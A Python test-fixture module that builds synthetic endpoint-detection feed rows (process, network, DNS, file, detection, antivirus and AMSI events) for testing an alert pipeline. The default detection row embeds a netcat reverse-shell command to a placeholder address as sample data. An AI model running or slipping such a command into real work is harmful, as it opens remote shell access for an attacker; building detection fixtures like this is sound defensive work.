"""Feed rows exactly as the agent builds them (columns are strings; see tmp agent-feeds contract).

Sources: 14_agent_daemon/sensor_events.rs (event tables), sensor_alerts.rs (detections, av_*),
sink.rs (action_result), 10_.../live_query.rs (LiveQuery data)."""

import json
import time
from typing import Any


def item(feed: str, columns: dict[str, str], ts: int | None = None) -> dict[str, Any]:
    return {"query": feed, "timestamp": ts or int(time.time()), "columns": columns}


def process(
    pid: int,
    parent: int,
    path: str,
    cmdline: str,
    ts: int | None = None,
    uid: int = 0,
    *,
    guid: str = "",
    parent_guid: str = "",
) -> dict[str, Any]:
    """A `process_events` row; `guid`/`parent_guid` only from agents with the detection context."""
    t = ts or int(time.time())
    columns = {
        "pid": str(pid),
        "path": path,
        "mode": "execve",
        "cmdline": cmdline,
        "uid": str(uid),
        "parent": str(parent),
        "time": str(t),
        "eid": f"18df7e55:{pid}:{guid.rsplit(':', 1)[-1] if guid else 0}",
        "syscall": "execve",
    }
    if guid or parent_guid:
        columns.update(process_guid=guid, parent_guid=parent_guid)
    return item("process_events", columns, t)


def network(pid: int, exe: str, remote: str, port: int, sni: str = "", ts: int | None = None) -> dict[str, Any]:
    t = ts or int(time.time())
    return item(
        "network_connections",
        {
            "time": str(t),
            "pid": str(pid),
            "uid": "1000",
            "executable": exe,
            "direction": "out",
            "protocol": "tcp",
            "remote_address": remote,
            "remote_port": str(port),
            "local_port": "51234",
            "sni": sni,
            "count": "3",
            "bytes_sent": "1200",
            "bytes_received": "48000",
            "container_id": "",
            "eid": f"18df7e55:n{pid}:0",
        },
        t,
    )


def dns(pid: int, exe: str, query: str, ts: int | None = None) -> dict[str, Any]:
    t = ts or int(time.time())
    return item(
        "dns_events",
        {
            "time": str(t),
            "pid": str(pid),
            "uid": "1000",
            "executable": exe,
            "query": query,
            "query_type": "A",
            "resolver": "10.0.0.53",
            "count": "1",
            "container_id": "",
            "eid": f"18df7e55:d{pid}:0",
        },
        t,
    )


def file(pid: int, exe: str, action: str, target: str, ts: int | None = None) -> dict[str, Any]:
    t = ts or int(time.time())
    return item(
        "file_events",
        {
            "time": str(t),
            "pid": str(pid),
            "uid": "0",
            "executable": exe,
            "action": action,
            "target_path": target,
            "dest_path": "",
            "count": "1",
            "container_id": "",
            "eid": f"18df7e55:f{pid}:0",
        },
        t,
    )


def detection(
    alert_id: str,
    pid: int,
    severity: str = "high",
    *,
    name: str = "Reverse shell",
    mitre: str = "T1059",
    exe: str = "/usr/bin/nc",
    sha256: str = "",
    user: str = "root",
    incident: str = "",
    ts: int | None = None,
    ppid: str = "1",
) -> dict[str, Any]:
    """``ppid``: the parent; detections of the same rule from the same parent within 10 minutes are one alert
    (openedr/alerts.py ``_fold_repeats``), so separate alerts of one rule need separate parents."""
    t = ts or int(time.time())
    return item(
        "detections",
        {
            "alert_id": alert_id,
            "schema": "1",
            "policy_id": f"PROD-{name}",
            "name": name,
            "severity": severity,
            "mitre": mitre,
            "mitre_primary": mitre.split(",")[0],
            "pid": str(pid),
            "ppid": ppid,
            "uid": "0",
            "user": user,
            "exe": exe,
            "parent_exe": "bash",
            "cmdline": f"{exe} -e /bin/sh 10.9.9.9 4444",
            "container_id": "",
            "event_ts": str(t),
            "received_ts": str(t),
            "details": "reverse shell | exec /usr/bin/nc",
            "subject": "",
            "actions": "alert",
            "sensor_boot_id": "18df7e55",
            "sensor_seq": "7",
            "alert_group_id": "",
            "incident_id": incident,
            "batch_id": "",
            "batched_before": "",
            "sha256": sha256,
            "image_name": "",
            "container_name": "",
            "pod_name": "",
            "namespace": "",
        },
        t,
    )


def amsi_event(
    event_id: str,
    *,
    blocked: bool = True,
    threat: str = "Test/AMSI-Script",
    ts: int | None = None,
    result: str | None = None,
    sha256: str = "cd" * 32,
) -> dict[str, Any]:
    """A Windows AMSI detection as the agent's scanner writes it (av_events, ``trigger=amsi``, no quarantine)."""
    t = ts or int(time.time())
    return item(
        "av_events",
        {
            "event_id": event_id,
            "schema": "1",
            "kind": "clean",
            "correlation_id": "",
            "quarantine_id": "",
            "threat_name": threat,
            "threat_type": "malware",
            "path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "sha256": sha256,
            "succeeded": "true" if blocked else "false",
            "result": result or ("blocked" if blocked else "reported"),
            "trigger": "amsi",
            "scan_type": "amsi",
            "pid": "4321",
            "process_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "app_name": "PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe_10.0",
            "script_kind": "powershell",
            "event_ts": str(t),
            "received_ts": str(t),
            "sensor_boot_id": "",
            "sensor_seq": "0",
        },
        t,
    )


def amsi_summary(event_id: str, ts: int | None = None) -> dict[str, Any]:
    t = ts or int(time.time())
    counters = {"scans": "40", "detections": "2", "blocked": "1", "reported": "1", "unavailable": "3"}
    counters |= {"rate_limited": "0", "oversize": "0", "window_s": "300"}
    columns = {"event_id": event_id, "schema": "1", "kind": "amsi_summary", "trigger": "amsi", **counters}
    return item(
        "av_events", columns | {"event_ts": str(t), "received_ts": str(t), "sensor_boot_id": "", "sensor_seq": "0"}, t
    )


def av_event(
    event_id: str,
    kind: str,
    *,
    succeeded: str = "true",
    severity: str = "",
    threat: str = "EICAR-Test",
    sha256: str = "",
    path: str = "/tmp/eicar.com",
    ts: int | None = None,
    quarantine_id: str = "q-1",
    trigger: str = "on_access",
) -> dict[str, Any]:
    t = ts or int(time.time())
    return item(
        "av_events",
        {
            "event_id": event_id,
            "schema": "1",
            "kind": kind,
            "correlation_id": "oa-1",
            "quarantine_id": quarantine_id,
            "threat_name": threat,
            "threat_type": "test",
            "path": path,
            "sha256": sha256,
            "succeeded": succeeded,
            "result": "quarantined",
            "trigger": trigger,
            "event_ts": str(t),
            "received_ts": str(t),
            "sensor_boot_id": "18df7e55",
            "sensor_seq": "9",
            "pid": "",
            "pid_start_ticks": "",
            "findings": "",
            "severity": severity,
        },
        t,
    )


def live_query_result(action_id: str, rows: list[list[str]]) -> dict[str, Any]:
    data = {
        "type": "sensor.response.liveQuery",
        "queryMeta": {"queryId": None, "rowCount": len(rows)},
        "columns": [{"name": "name", "type": "TEXT"}, {"name": "version", "type": "TEXT"}],
        "rows": rows,
    }
    now = int(time.time())
    return item(
        "action_result",
        {
            "command_id": action_id,
            "action_id": action_id,
            "status": "success",
            "reason": "",
            "message": f"{len(rows)} linha(s)",
            "started_at": str(now),
            "finished_at": str(now),
            "from_cache": "false",
            "data": json.dumps(data),
            "data_truncated": "false",
        },
        now,
    )
